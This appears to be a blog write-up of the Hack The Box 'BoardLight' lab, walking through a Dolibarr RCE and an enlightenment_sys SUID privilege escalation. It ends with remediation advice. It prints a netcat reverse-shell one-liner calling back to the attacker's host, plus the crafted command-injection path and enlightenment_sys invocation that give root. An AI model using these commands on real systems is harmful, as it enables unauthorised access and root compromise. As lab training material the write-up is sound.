---
layout: post
title: "Hack The Box: BoardLight"
box: "BoardLight"
box_ip: "10.129.231.37"
box_os: "Linux"
box_difficulty: "Easy"
box_image: /assets/images/machines/BoardLight.png
categories: [hackthebox]
tags: [hackthebox, Enterprise Network, Vulnerability Assessment, Protocols, Software & OS exploitation, Code Injection, PHP, Bash, Apache, Linux]
---

BoardLight is an easy difficulty Linux machine that features a Dolibarr instance vulnerable to CVE-2023-30253. This vulnerability is leveraged to gain access as www-data. After enumerating and dumping the web configuration file contents, plaintext credentials lead to SSH access to the machine. Enumerating the system, a SUID binary related to enlightenment is identified which is vulnerable to privilege escalation via CVE-2022-37706 and can be abused to leverage a root shell.

### Initial Enumeration
Nmap scan.
```terminal
└──╼ [★]$ sudo nmap -sS -sV -sC -T4 -O 10.129.231.37
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-27 06:46 EST
Nmap scan report for 10.129.231.37
Host is up (0.0086s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 06:2d:3b:85:10:59:ff:73:66:27:7f:0e:ae:03:ea:f4 (RSA)
|   256 59:03:dc:52:87:3a:35:99:34:44:74:33:78:31:35:fb (ECDSA)
|_  256 ab:13:38:e4:3e:e0:24:b4:69:38:a9:63:82:38:dd:f4 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: Apache/2.4.41 (Ubuntu)
Device type: general purpose|router
Running: Linux 5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
It found 2 open ports 22 (SSH), 80 (HTTP).
```terminal
└──╼ [★]$ feroxbuster --url http://10.129.231.37/
403      GET        9l       28w      278c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        9l       31w      275c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
301      GET        9l       28w      315c http://10.129.231.37/images => http://10.129.231.37/images/
301      GET        9l       28w      311c http://10.129.231.37/js => http://10.129.231.37/js/
301      GET        9l       28w      312c http://10.129.231.37/css => http://10.129.231.37/css/
200      GET        6l       12w      491c http://10.129.231.37/images/user.png
200      GET        6l       57w     1878c http://10.129.231.37/images/youtube.png
200      GET        5l       55w     1797c http://10.129.231.37/images/linkedin.png
200      GET        5l       23w     1217c http://10.129.231.37/images/location-white.png
200      GET        5l       14w     1227c http://10.129.231.37/images/insta.png
200      GET        3l       10w      667c http://10.129.231.37/images/telephone-white.png
200      GET        9l       24w     2405c http://10.129.231.37/images/d-2.png
200      GET        6l       52w     1968c http://10.129.231.37/images/twitter.png
200      GET        7l       48w     3995c http://10.129.231.37/images/d-5.png
200      GET        5l       12w      847c http://10.129.231.37/images/envelope-white.png
200      GET        5l       48w     1493c http://10.129.231.37/images/fb.png
200      GET       11l       50w     2892c http://10.129.231.37/images/d-1.png
200      GET      100l      178w     1904c http://10.129.231.37/css/responsive.css
404      GET        1l        3w       16c http://10.129.231.37/portfolio.php
200      GET      714l     1381w    13685c http://10.129.231.37/css/style.css
200      GET      348l     2369w   178082c http://10.129.231.37/images/map-img.png
200      GET        2l     1276w    88145c http://10.129.231.37/js/jquery-3.4.1.min.js
200      GET     4437l    10973w   131639c http://10.129.231.37/js/bootstrap.js
200      GET      294l      633w     9209c http://10.129.231.37/do.php
200      GET      517l     1053w    15949c http://10.129.231.37/index.php
200      GET      280l      652w     9100c http://10.129.231.37/about.php
200      GET      294l      635w     9426c http://10.129.231.37/contact.php
200      GET    10038l    19587w   192348c http://10.129.231.37/css/bootstrap.css
200      GET      536l     2364w   201645c http://10.129.231.37/images/who-img.jpg
200      GET      517l     1053w    15949c http://10.129.231.37/
```
```terminal
└──╼ [★]$ ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt -u http://10.129.231.37/FUZZ -e .php 

images                  [Status: 301, Size: 315, Words: 20, Lines: 10, Duration: 14ms]
index.php               [Status: 200, Size: 15949, Words: 6243, Lines: 518, Duration: 40ms]
#                       [Status: 200, Size: 15949, Words: 6243, Lines: 518, Duration: 40ms]
#.php                   [Status: 200, Size: 15949, Words: 6243, Lines: 518, Duration: 42ms]
#.php                   [Status: 200, Size: 15949, Words: 6243, Lines: 518, Duration: 50ms]
contact.php             [Status: 200, Size: 9426, Words: 3295, Lines: 295, Duration: 32ms]
about.php               [Status: 200, Size: 9100, Words: 3084, Lines: 281, Duration: 30ms]
css                     [Status: 301, Size: 312, Words: 20, Lines: 10, Duration: 8ms]
do.php                  [Status: 200, Size: 9209, Words: 3173, Lines: 295, Duration: 16ms]
js                      [Status: 301, Size: 311, Words: 20, Lines: 10, Duration: 13ms]
.php                    [Status: 403, Size: 278, Words: 20, Lines: 10, Duration: 8ms]
.hta                    [Status: 403, Size: 278, Words: 20, Lines: 10, Duration: 8ms]
.hta.php                [Status: 403, Size: 278, Words: 20, Lines: 10, Duration: 14ms]
.htaccess.php           [Status: 403, Size: 278, Words: 20, Lines: 10, Duration: 16ms]
.htaccess               [Status: 403, Size: 278, Words: 20, Lines: 10, Duration: 19ms]
.htpasswd               [Status: 403, Size: 278, Words: 20, Lines: 10, Duration: 19ms]
.htpasswd.php           [Status: 403, Size: 278, Words: 20, Lines: 10, Duration: 20ms]
.php                    [Status: 403, Size: 278, Words: 20, Lines: 10, Duration: 23ms]
about.php               [Status: 200, Size: 9100, Words: 3084, Lines: 281, Duration: 15ms]
contact.php             [Status: 200, Size: 9426, Words: 3295, Lines: 295, Duration: 14ms]
css                     [Status: 301, Size: 312, Words: 20, Lines: 10, Duration: 9ms]
do.php                  [Status: 200, Size: 9209, Words: 3173, Lines: 295, Duration: 10ms]
images                  [Status: 301, Size: 315, Words: 20, Lines: 10, Duration: 10ms]
index.php               [Status: 200, Size: 15949, Words: 6243, Lines: 518, Duration: 8ms]
index.php               [Status: 200, Size: 15949, Words: 6243, Lines: 518, Duration: 23ms]
js                      [Status: 301, Size: 311, Words: 20, Lines: 10, Duration: 10ms]
server-status           [Status: 403, Size: 278, Words: 20, Lines: 10, Duration: 8ms]
```
I combined two methods using Feroxbuster and ffuf. I checked those directories, but there wasn't anything interesting at all.
I've checked the source code of the main page and found there a host.

<img width="346" height="17" alt="image" src="https://github.com/user-attachments/assets/deb62675-ab8c-4439-af93-9bd9ac455eb9" />

I add it into /etc/hosts.

### Gaining Accesss

```terminal
└──╼ #cat /etc/hosts
10.129.231.37   board.htb
```
Using gobuster I start enumeration, to found a vhost and I did found. I had to add into /etc/hosts.
```terminal
└──╼ #gobuster vhost -u http://board.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt --append-domain
Found: crm.board.htb Status: 200 [Size: 6360]
Progress: 114442 / 114443 (100.00%)
```
The webpage look like this. Software that are running on that server is Dolibarr 17.0.0

<img width="742" height="504" alt="image" src="https://github.com/user-attachments/assets/3f1a12de-0465-4450-ba36-264f63b67a61" />

At first I checked is that software have default credentials and it have. Also those credentials `admin:admin` are worked.

<img width="689" height="62" alt="image" src="https://github.com/user-attachments/assets/862f53e1-a5fa-4c50-815d-2dcf916bad00" />

Later on I google that version out, to check if that software have vulnerability, found RCE exacly for that version.
I download it https://github.com/Rubikcuv5/cve-2023-30253/blob/main/CVE-2023-30253.py insert url,username,password and command to execute and it worked.
Dolibarr includes a built-in Website module (/website/index.php) that allows authorized users to create and edit custom web pages stored as PHP files on the server. To prevent users without full dynamic-code permissions from injecting arbitrary PHP code into page content, Dolibarr implemented an input sanitization check.
```terminal
┌─[eu-dedivip-1]─[10.10.14.241]─[anogota9@htb-ahdokvp1su]─[~]
└──╼ [★]$ python3 CVE-2023-30253.py --url http://crm.board.htb -u admin -p admin -c "ls -l"
      ___           ___           ___     
     /\  \         /\__\         /\  \    
    /::\  \       /:/  /        /::\  \   
   /:/\:\  \     /:/  /        /:/\:\  \  
  /:/  \:\  \   /:/__/  ___   /::\~\:\  \ 
 /:/__/ \:\__\  |:|  | /\__\ /:/\:\ \:\__\
 \:\  \  \/__/  |:|  |/:/  / \:\~\:\ \/__/
  \:\  \        |:|__/:/  /   \:\ \:\__\  
   \:\  \        \::::/__/     \:\ \/__/  
    \:\__\        ~~~~          \:\__\    
     \/__/                       \/__/    

 ___ __ ___ ____   ____ __ ___ ___ ____
|_  )  \_  )__ /__|__ //  \_  ) __|__ /
 / / () / / |_ \___|_ \ () / /|__ \|_ \
/___\__/___|___/  |___/\__/___|___/___/
                                       

[+] By Rubikcuv5.
    
[*] Url: http://crm.board.htb
[*] User: admin
[*] Password: admin
[*] Command: ls -l
[*] Verifying accessibility of URL:http://crm.board.htb/admin/index.php
[*] Attempting login to http://crm.board.htb/admin/index.php as admin
[+] Login successfully!
[*] Creating web site ...
[+] Web site was create successfully!
[*] Creating web page ...
[+] Web page was create successfully!
[*] Executing command ls -l
[+] Command execution successful :
    total 228
    drwxr-xr-x 2 www-data www-data   4096 Mar  4  2023 class
    -rw-r--r-- 1 www-data www-data 201698 Mar  4  2023 index.php
    drwxr-xr-x 2 www-data www-data   4096 Mar  4  2023 lib
    drwxr-xr-x 2 www-data www-data   4096 Mar  4  2023 samples
    -rw-r--r-- 1 www-data www-data  12899 Mar  4  2023 websiteaccount_card.php
[+] Information retrieved successfully!
```
So I had to remove `ls -l` and insert there a revershell.
```terminal
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.10.14.241 4444 >/tmp/f
```
And I obtain a shell as www-data.
In the /home directory was only one user larissa, so I had found password for that user, I look around and found conf.php in `/var/www/html/crm.board.htb/htdocs/conf`
And there was credentials.
```terminal
www-data@boardlight:~/html/crm.board.htb/htdocs/conf$ cat conf.php
<?php
//
// File generated by Dolibarr installer 17.0.0 on May 13, 2024
//
// Take a look at conf.php.example file for an example of conf.php file
// and explanations for all possibles parameters.
//
$dolibarr_main_url_root='http://crm.board.htb';
$dolibarr_main_document_root='/var/www/html/crm.board.htb/htdocs';
$dolibarr_main_url_root_alt='/custom';
$dolibarr_main_document_root_alt='/var/www/html/crm.board.htb/htdocs/custom';
$dolibarr_main_data_root='/var/www/html/crm.board.htb/documents';
$dolibarr_main_db_host='localhost';
$dolibarr_main_db_port='3306';
$dolibarr_main_db_name='dolibarr';
$dolibarr_main_db_prefix='llx_';
$dolibarr_main_db_user='dolibarrowner';
$dolibarr_main_db_pass='serverfun2$2023!!';
$dolibarr_main_db_type='mysqli';
$dolibarr_main_db_character_set='utf8';
$dolibarr_main_db_collation='utf8_unicode_ci';
// Authentication settings
$dolibarr_main_authentication='dolibarr';
```
Because many times passwords are reused, I test that password with user Larissa via SSH.
And it worked. `larissa:serverfun2$2023!!`
```terminal
larissa@boardlight:~$ id
uid=1000(larissa) gid=1000(larissa) groups=1000(larissa),4(adm)
larissa@boardlight:~$ cat user.txt 
0e2d79779f36fc6dd840b******
```
### Privilege Escalation
I upload a linpeas via python http.server and it suggest me a exploit `CVE-2022-37706` is local privilege escalation (LFE) vulnerability in the Enligtenment Linux window manager (versions prio to 0.25.4) that allows any low-privileged local user to execute arbitrary commends as root.
The flaw exists in `enlightenment_sys`,a SUID-root helper binary that falls to properly sanitize device panthames before passing them to a shell via the C `system()` function.
I could upload exploit on machine and run it out, this will give me access as root.
https://github.com/MaherAzzouzi/CVE-2022-37706-LPE-exploit/blob/main/exploit.sh
And also I can make in manual way.
```bash
1. Create a Malious Payload. The attacker creates an executable script in a user-writable directory (/tmp/exploit) containg /bin/sh
2. Craft a Traversal path with Command Injection. Attacker creates a directory structure inside /tmp whose name contains a shell command separator (;), such as: mkdir -p "/dev/../tmp/;/tmp/exploit"
3. Trigger enlightenment_sys attacker invokes the SUID binary with the mount action and passes the crafted directory as the device argument: /usr/lib/enlightenment/utils/enlightenment_sys /bin/mount -o noexec,nosuid,utf8,nodev,iocharset=utf8,utf8=0,utf8=1,uid=$(id -u), "/dev/../tmp/;/tmp/exploit" /tmp///net
4. Root Execution enlightenment_sys verifies that the string start with /dev/, passes the path, and constructs a /bin/mount command strings. When system() passes that string to /bin/sh, the semicolon terminates the mount command early and executes /tmp/exploit with UID 0 (root), spawning an interactive root shell.
```
```terminal
# id
uid=0(root) gid=0(root) groups=0(root),4(adm),1000(larissa)
# cat /root/root.txt
3415a415bbccf061e0a37*******
```
### Summary

Attack chain: content discovery on the main site found nothing interesting, but reviewing the homepage source revealed a hostname (board.htb) → added it to /etc/hosts and brute-forced vhosts with gobuster, finding crm.board.htb running Dolibarr 17.0.0 → logged in with default credentials admin:admin → exploited CVE-2023-30253, an authenticated RCE in Dolibarr's Website module that bypasses PHP-injection sanitization when creating custom web pages → got a www-data shell → found the Dolibarr conf.php containing the database password in plaintext → reused that password for the only local user, larissa, over SSH (classic password reuse) → ran linpeas, which flagged CVE-2022-37706, a SUID privilege-escalation bug in enlightenment_sys → exploited it by crafting a directory name under /tmp containing a shell command separator (;), passing it as a "device" argument to a mount command the SUID binary builds and runs via system(), which caused the injected command to execute as root.

This box paired a well-known CMS RCE pattern (a "safe" page-builder feature whose input sanitization can be bypassed to smuggle executable PHP) with a nicely explained classic SUID/command-injection bug: enlightenment_sys trusted that a path starting with /dev/ was safe to hand to system(), but never checked for shell metacharacters later in the string, so a semicolon in a crafted directory name was enough to break out of the intended mount command and run anything as root. The password-reuse step (one plaintext DB credential from a config file) was, as usual, the quiet connective tissue between the two bigger vulnerabilities.

Remediation: change default credentials on any CMS/admin panel immediately after installation and patch Dolibarr past the version affected by CVE-2023-30253; never store database or application credentials in plaintext inside web-accessible config files, and enforce unique passwords per account/service so one leaked credential can't be reused to pivot between the web app and SSH; and remove or patch unused SUID binaries like enlightenment_sys on servers that don't actually need the Enlightenment desktop environment, since any SUID-root helper that shells out via system() without rigorous input sanitization is a privilege-escalation risk by design.

<script>
document.addEventListener("DOMContentLoaded", function() {
  const content = document.querySelector('.markdown-body');
  if (!content) return;

  // Automatyczne dane z Front Matter na górze strony
  const boxName = "{{ page.box }}";
  const boxIp = "{{ page.box_ip }}";
  const boxOs = "{{ page.box_os }}";
  const boxDiff = "{{ page.box_difficulty }}";

  if (!boxName) return;

  // 1. Tworzymy kontener dwukolumnowy (Sidebar + Tekst)
  const wrapper = document.createElement('div');
  wrapper.className = 'blog-layout-wrapper';

  // 2. Tworzymy boczny panel (Sidebar)
  const aside = document.createElement('aside');
  aside.className = 'dynamic-sidebar';
  aside.innerHTML = `<h3 class="sidebar-box-title">HTB: ${boxName}</h3>`;
  
  const ul = document.createElement('ul');
  ul.className = 'sidebar-menu';

  // AUTOMATYKA: Łapiemy wszystkie prawdziwe podrozdziały (h2) z Twojego tekstu
  const headings = content.querySelectorAll('h2');
  
  if (headings.length > 0) {
    headings.forEach((heading, index) => {
      // Generujemy bezpieczne ID dla linku, jeśli nagłówek go nie ma
      if (!heading.id) {
        heading.id = 'section-' + index;
      }
      
      const li = document.createElement('li');
      // Pierwszy element dostaje klasę 'active' na start
      li.className = 'sidebar-item' + (index === 0 ? ' active' : '');
      li.innerHTML = `<a href="#${heading.id}">${heading.innerText}</a>`;
      ul.appendChild(li);
    });
  } else {
    // Rezerwowy punkt, gdyby w poście nie było jeszcze żadnych nagłówków h2
    const li = document.createElement('li');
    li.className = 'sidebar-item active';
    li.innerHTML = `<a href="#">overview</a>`;
    ul.appendChild(li);
  }
  aside.appendChild(ul);

  // 3. Kontener na właściwy tekst artykułu
  const articleContainer = document.createElement('div');
  articleContainer.className = 'main-article-content';

  // Przebudowa struktury kodu na stronie
  content.parentNode.insertBefore(wrapper, content);
  wrapper.appendChild(aside);
  wrapper.appendChild(articleContainer);
  articleContainer.appendChild(content);

  // 4. Generowanie paska parametrów pod głównym tytułem (h1)
  const mainTitle = articleContainer.querySelector('h1');
  if (boxIp || boxOs || boxDiff) {
    const metaBar = document.createElement('div');
    metaBar.className = 'post-htb-metadata-bar';

    const osIcon = boxOs && boxOs.toLowerCase() === 'linux' ? '🐧' : '🪟';
    
    metaBar.innerHTML = `
      <div class="meta-bar-item">
        <span class="meta-bar-label">TARGET IP:</span>
        <span class="meta-bar-value target-ip">${boxIp ? boxIp : 'N/A'}</span>
      </div>
      <div class="meta-bar-item">
        <span class="meta-bar-label">OS:</span>
        <span class="meta-bar-value">${osIcon} ${boxOs ? boxOs : 'N/A'}</span>
      </div>
      <div class="meta-bar-item">
        <span class="meta-bar-label">DIFFICULTY:</span>
        <span class="meta-bar-value diff-text ${boxDiff ? boxDiff.toLowerCase() : ''}">${boxDiff ? boxDiff : 'N/A'}</span>
      </div>
    `;

    // Wstrzykujemy pasek idealnie pod główny nagłówek h1 (np. Anogota9)
    if (mainTitle) {
      mainTitle.parentNode.insertBefore(metaBar, mainTitle.nextSibling);
    } else {
      content.insertBefore(metaBar, content.firstChild);
    }
  }

  // Automatyczne przełączanie podświetlenia menu podczas przewijania strony (Scroll Spy)
  window.addEventListener('scroll', () => {
    let current = '';
    headings.forEach(heading => {
      const headingTop = heading.getBoundingClientRect().top;
      if (headingTop < 100) {
        current = heading.id;
      }
    });

    if (current) {
      document.querySelectorAll('.sidebar-item').forEach(li => {
        li.classList.remove('active');
        const a = li.querySelector('a');
        if (a && a.getAttribute('href') === `#${current}`) {
          li.classList.add('active');
        }
      });
    }
  });
});
</script>
